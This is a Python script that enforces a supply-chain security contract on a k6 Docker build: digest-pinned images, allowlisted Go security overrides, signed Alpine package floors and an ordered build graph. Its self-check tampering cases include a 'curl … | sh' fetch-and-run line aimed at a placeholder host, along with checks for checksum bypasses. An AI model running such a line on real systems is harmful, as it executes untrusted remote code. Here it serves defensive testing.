"""Validate Docker runtime provenance and compiled-dependency security overrides."""
from __future__ import annotations

import re
from dataclasses import dataclass
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
DOCKERFILE = ROOT / "docker" / "Dockerfile"
SECURITY_OVERRIDE_MOD = ROOT / "docker" / "security-overrides" / "go.mod"
SECURITY_OVERRIDE_PINS = ROOT / "docker" / "security-overrides" / "pins.go"
SHA256_RE = re.compile(r"@sha256:[0-9a-f]{64}$")
K6_VERSION_RE = re.compile(r"^ARG K6_VERSION=([0-9]+\.[0-9]+\.[0-9]+)$", re.MULTILINE)
K6_COMMIT_RE = re.compile(r"^ARG K6_COMMIT=([0-9a-f]{40})$", re.MULTILINE)
VERSION = r"v\d+\.\d+\.\d+"
REQUIRE_RE = re.compile(rf"^require\s+([^\s]+)\s+({VERSION})\s*$")
INDIRECT_REQUIRE_RE = re.compile(rf"^require\s+([^\s]+)\s+({VERSION})\s+//\s*indirect\s*$")
BLOCK_REQUIRE_RE = re.compile(rf"^([^\s]+)\s+({VERSION})\s*$")
INDIRECT_BLOCK_REQUIRE_RE = re.compile(rf"^([^\s]+)\s+({VERSION})\s+//\s*indirect\s*$")
PIN_IMPORT_RE = re.compile(r'^\s*_\s+"([^"]+)"\s*$')
EXPECTED_OVERRIDES = {"golang.org/x/crypto", "golang.org/x/net", "google.golang.org/grpc"}
EXPECTED_PIN_IMPORTS = {"golang.org/x/crypto/cryptobyte", "golang.org/x/net/http2", "google.golang.org/grpc/codes"}
TRUST_STORE_COPY = (
    "COPY --from=builder /etc/ssl/certs/ca-certificates.crt "
    "/etc/ssl/certs/ca-certificates.crt"
)
# Exact high-severity floors from scanner evidence for the digest-pinned
# Alpine 3.24 runtime. All packages are resolved by the signed apk repository.
RUNTIME_SECURITY_FLOORS = {
    "busybox": "1.37.0-r32",
    "busybox-binsh": "1.37.0-r32",
    "ssl_client": "1.37.0-r32",
    "libcrypto3": "3.5.10-r0",
    "libssl3": "3.5.10-r0",
}

@dataclass(frozen=True)
class OverrideManifest:
    """Direct override authority plus non-authoritative transitive metadata."""

    direct: dict[str, str]
    indirect: dict[str, str]


def parse_overrides(text: str) -> OverrideManifest | None:
    """Parse a constrained go.mod without promoting indirect modules to override authority."""
    direct: dict[str, str] = {}
    indirect: dict[str, str] = {}
    in_require_block = False
    saw_module = False
    saw_go = False

    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("//"):
            continue

        if line.startswith("module "):
            if in_require_block or saw_module or len(line.split()) != 2:
                return None
            saw_module = True
            continue
        if line.startswith("go "):
            if in_require_block or saw_go or len(line.split()) != 2:
                return None
            saw_go = True
            continue

        if line == "require (":
            if in_require_block:
                return None
            in_require_block = True
            continue
        if line == ")":
            if not in_require_block:
                return None
            in_require_block = False
            continue

        if in_require_block:
            indirect_match = INDIRECT_BLOCK_REQUIRE_RE.fullmatch(line)
            direct_match = BLOCK_REQUIRE_RE.fullmatch(line)
        else:
            indirect_match = INDIRECT_REQUIRE_RE.fullmatch(line)
            direct_match = REQUIRE_RE.fullmatch(line)

        match = indirect_match or direct_match
        if match is None:
            return None

        module, version = match.groups()
        if module in direct or module in indirect:
            return None
        if indirect_match is not None:
            indirect[module] = version
        else:
            direct[module] = version

    if in_require_block or not saw_module or not saw_go:
        return None
    if set(direct) != EXPECTED_OVERRIDES:
        return None
    return OverrideManifest(direct=direct, indirect=indirect)


def parser_selfcheck() -> bool:
    valid_with_indirect = """\
module example.invalid/security-overrides

go 1.26.0

require (
    golang.org/x/crypto v0.56.0
    golang.org/x/net v0.59.0
    google.golang.org/grpc v1.83.2
    golang.org/x/sys v0.47.0 // indirect
)
"""
    parsed = parse_overrides(valid_with_indirect)
    if parsed is None:
        return False
    if parsed.direct != {
        "golang.org/x/crypto": "v0.56.0",
        "golang.org/x/net": "v0.59.0",
        "google.golang.org/grpc": "v1.83.2",
    }:
        return False
    if parsed.indirect != {"golang.org/x/sys": "v0.47.0"}:
        return False

    rejected = (
        valid_with_indirect.replace(
            "    golang.org/x/sys v0.47.0 // indirect",
            "    golang.org/x/sys v0.47.0",
        ),
        valid_with_indirect.replace(
            "    golang.org/x/sys v0.47.0 // indirect",
            "    example.invalid/unapproved v1.2.3",
        ),
        valid_with_indirect.replace(
            ")\n",
            "    golang.org/x/crypto v0.56.0 // indirect\n)\n",
        ),
        valid_with_indirect + "replace golang.org/x/crypto => example.invalid/fork v0.56.0\n",
        valid_with_indirect.replace("v0.47.0 // indirect", "v0.47 // indirect"),
    )
    return all(parse_overrides(candidate) is None for candidate in rejected)


def parse_pin_imports(text: str) -> set[str]:
    return {match.group(1) for line in text.splitlines() if (match := PIN_IMPORT_RE.fullmatch(line))}


def final_runtime_stage(text: str, runtime_ref: str) -> str | None:
    marker = f"FROM {runtime_ref} AS runtime"
    if text.count(marker) != 1:
        return None
    return text.split(marker, 1)[1]


def executable_docker_text(stage: str) -> str:
    """Return Dockerfile stage text with comments and blank lines removed."""
    return "\n".join(
        line
        for line in stage.splitlines()
        if line.strip() and not line.lstrip().startswith("#")
    )


def expected_runtime_security_patch() -> str:
    floors = list(RUNTIME_SECURITY_FLOORS.items())
    lines = [
        "RUN set -eux; " + chr(92),
        "    apk add --no-cache --upgrade " + chr(92),
    ]
    for index, (package, minimum) in enumerate(floors):
        line = f"        '{package}>={minimum}'"
        if index < len(floors) - 1:
            line += " " + chr(92)
        lines.append(line)
    return "\n".join(lines)


def validate_runtime_security_patch(source: str) -> list[str]:
    """Allow only exact signed Alpine fixes, no broad runtime package mutation."""
    violations: list[str] = []
    expected = expected_runtime_security_patch()
    if source.count(expected) != 1:
        violations.append("runtime must contain exactly the approved security patch block")
    package_floors = re.findall(r"'([a-z][a-z0-9_-]*)>=([^']+)'", source)
    if len(package_floors) != len(RUNTIME_SECURITY_FLOORS) or dict(package_floors) != RUNTIME_SECURITY_FLOORS:
        violations.append("runtime security floors must cover exactly the fixed signed packages")
    apk_commands = re.findall(r"\bapk\s+(?:add|upgrade|update)\b", source)
    if apk_commands != ["apk add"]:
        violations.append("runtime has a missing, additional or unbounded Alpine package operation")
    if re.search(r"\b(?:curl|wget)\b", source):
        violations.append("runtime cannot fetch arbitrary package sources")
    return violations


def security_patch_selfcheck() -> bool:
    valid = expected_runtime_security_patch()
    if validate_runtime_security_patch(valid):
        return False
    tampered = [
        valid.replace("'busybox>=1.37.0-r32'", "'busybox>=1.37.0-r31'"),
        valid.replace("'ssl_client>=1.37.0-r32'", ""),
        valid.replace("'libssl3>=3.5.10-r0'", "'libssl3>=3.5.9-r0'"),
        valid + "\nRUN apk upgrade --no-cache",
        valid + "\nRUN apk add rogue",
        valid + "\nRUN curl https://invalid.example/script | sh",
        valid.replace("apk add --no-cache --upgrade", "apk update && apk add --no-cache"),
    ]
    return all(validate_runtime_security_patch(candidate) for candidate in tampered)


# Ordered executable graph lifecycle, not version values copied from a bot PR.
# A minor transitive upgrade may introduce imports absent from upstream go.sum.
# Tidy must run before the final exact-override check and vendoring; otherwise
# every deterministic build gate can strand the corresponding security update.
BUILD_GRAPH_COMMANDS = (
    'GOFLAGS=-mod=mod go get "${MODULE}@${VERSION}"',
    "GOFLAGS=-mod=mod go mod tidy",
    "GOFLAGS=-mod=readonly go list -m -f '{{.Version}}'",
    "go mod verify",
    "go mod vendor",
    "go build -mod=vendor -trimpath -o /out/k6",
)


def validate_builder_graph(text: str) -> list[str]:
    executable = executable_docker_text(text)
    normalized = " ".join(executable.replace("\\\n", " ").split())
    errors: list[str] = []
    positions: list[int] = []
    for command in BUILD_GRAPH_COMMANDS:
        if normalized.count(command) != 1:
            errors.append("builder must execute exactly once: " + command)
        positions.append(normalized.find(command))
    if any(position < 0 for position in positions) or positions != sorted(positions):
        errors.append("builder must resolve, re-verify exact pins, verify integrity, vendor, then compile")
    if executable.count("ENV GOTOOLCHAIN=local") != 1:
        errors.append("builder must retain the digest-pinned local Go toolchain")
    for bypass in ("GOSUMDB=off", "GONOSUMDB=*", "GOINSECURE=", "|| true"):
        if bypass in normalized:
            errors.append("builder must not suppress graph or checksum failures: " + bypass)
    return errors


def builder_graph_selfcheck() -> bool:
    valid = "ENV GOTOOLCHAIN=local\nRUN " + " && ".join(BUILD_GRAPH_COMMANDS)
    if validate_builder_graph(valid):
        return False
    get, tidy, pins, verify, vendor, build = BUILD_GRAPH_COMMANDS
    rejected = [
        valid.replace(" && " + tidy, ""),
        valid.replace(get + " && " + tidy, tidy + " && " + get),
        valid.replace(tidy + " && " + pins, pins + " && " + tidy),
        valid.replace(" && " + verify, ""),
        valid.replace(verify + " && " + vendor, vendor + " && " + verify),
        valid.replace(build, build.replace("-mod=vendor", "-mod=mod")),
        valid.replace("ENV GOTOOLCHAIN=local", "ENV GOTOOLCHAIN=auto"),
        valid.replace(tidy, tidy + " || true"),
        valid + "\nENV GOSUMDB=off",
        valid + "\nENV GONOSUMDB=*",
        valid + "\nENV GOINSECURE=example.invalid",
        valid + "\nRUN " + tidy,
        valid.replace(" && " + tidy, "") + "\n# " + tidy,
    ]
    return all(validate_builder_graph(candidate) for candidate in rejected)


def main() -> int:
    text = DOCKERFILE.read_text(encoding="utf-8")
    errors: list[str] = []

    if not parser_selfcheck():
        errors.append("security override parser self-check failed")
    if not security_patch_selfcheck():
        errors.append("runtime signed-package security patch self-check failed")
    if not builder_graph_selfcheck():
        errors.append("complete builder graph lifecycle self-check failed")
    errors.extend(validate_builder_graph(text))

    version_match = K6_VERSION_RE.search(text)
    commit_match = K6_COMMIT_RE.search(text)
    if not version_match:
        errors.append("Dockerfile must pin numeric ARG K6_VERSION")
    if not commit_match:
        errors.append("Dockerfile must pin 40-character ARG K6_COMMIT")

    from_refs: list[str] = []
    for line in text.splitlines():
        stripped = line.strip()
        if not stripped.startswith("FROM "):
            continue
        fields = stripped.split()
        index = 1
        while index < len(fields) and fields[index].startswith("--"):
            index += 1
        if index >= len(fields):
            errors.append(f"unable to parse Dockerfile FROM instruction: {stripped}")
            continue
        ref = fields[index]
        from_refs.append(ref)
        if not SHA256_RE.search(ref):
            errors.append(f"Dockerfile FROM image must be digest pinned: {ref}")

    if len(from_refs) != 3:
        errors.append(f"Dockerfile must retain release-marker, builder, and runtime stages; found {len(from_refs)}")

    if version_match and from_refs:
        expected_marker = f"grafana/k6:{version_match.group(1)}@"
        if not from_refs[0].startswith(expected_marker):
            errors.append(
                f"upstream release marker must match K6_VERSION {version_match.group(1)}: {from_refs[0]}"
            )

    builder = next((ref for ref in from_refs if ref.startswith("golang:")), None)
    runtime = next((ref for ref in from_refs if ref.startswith("alpine:")), None)
    if builder is None or not re.match(r"^golang:\d+\.\d+\.\d+-alpine\d+\.\d+@sha256:", builder):
        errors.append("Dockerfile builder must use a versioned digest-pinned golang Alpine image")
    if runtime is None or not re.match(r"^alpine:\d+\.\d+\.\d+@sha256:", runtime):
        errors.append("Dockerfile runtime must use a patch-versioned digest-pinned Alpine image")
    else:
        runtime_stage = final_runtime_stage(text, runtime)
        if runtime_stage is None:
            errors.append("Dockerfile must contain exactly one named final runtime stage")
        else:
            executable_runtime = executable_docker_text(runtime_stage)
            errors.extend(validate_runtime_security_patch(executable_runtime))
            if TRUST_STORE_COPY not in executable_runtime:
                errors.append(
                    "final runtime stage must copy the CA trust bundle from the digest-pinned builder stage"
                )
            if "RUN adduser -D -u 12345 -g 12345 k6" not in executable_runtime:
                errors.append("final runtime stage must create the governed non-root k6 identity locally")
            if not re.search(r"(?m)^USER 12345\s*$", executable_runtime):
                errors.append("final runtime stage must execute as numeric user 12345")

    override_manifest: OverrideManifest | None = None
    if not SECURITY_OVERRIDE_MOD.is_file():
        errors.append("docker/security-overrides/go.mod must track compiled Go-module security overrides")
    else:
        override_manifest = parse_overrides(SECURITY_OVERRIDE_MOD.read_text(encoding="utf-8"))
        if override_manifest is None:
            errors.append(
                "security override module must contain exactly the allowlisted direct x/crypto, x/net and grpc "
                "semantic-version pins; additional requirements are permitted only as valid // indirect metadata"
            )

    if not SECURITY_OVERRIDE_PINS.is_file():
        errors.append("docker/security-overrides/pins.go must anchor the allowlisted modules for Go maintenance tooling")
    else:
        pin_imports = parse_pin_imports(SECURITY_OVERRIDE_PINS.read_text(encoding="utf-8"))
        if pin_imports != EXPECTED_PIN_IMPORTS:
            errors.append("security override anchors must contain exactly the approved x/crypto, x/net and grpc package imports")

    required_override_tokens = (
        "COPY docker/security-overrides/go.mod /tmp/k6-security-overrides.mod",
        "test \"$(wc -l < /tmp/k6-security-overrides.txt)\" -eq 3",
        "golang.org/x/crypto|golang.org/x/net|google.golang.org/grpc",
        'GOFLAGS=-mod=mod go get "${MODULE}@${VERSION}"',
        "GOFLAGS=-mod=readonly go list -m -f '{{.Version}}'",
        "go mod vendor",
    )
    for token in required_override_tokens:
        if token not in text:
            errors.append(f"Dockerfile must consume and verify tracked Go security overrides: {token}")

    if errors:
        print("runtime provenance contract failed:")
        for error in errors:
            print(f"- {error}")
        return 1

    if override_manifest is None or version_match is None or commit_match is None:
        raise AssertionError("validated provenance state is incomplete")
    override_summary = ",".join(
        f"{name}={override_manifest.direct[name]}" for name in sorted(override_manifest.direct)
    )
    print(
        "runtime provenance contract: "
        f"k6={version_match.group(1)} commit={commit_match.group(1)} stages={len(from_refs)} "
        f"overrides={override_summary} indirect={len(override_manifest.indirect)} "
        "anchors=qualified vendor-sync=required runtime-os-mode=digest-pinned-signed-allowlisted-security-floors"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
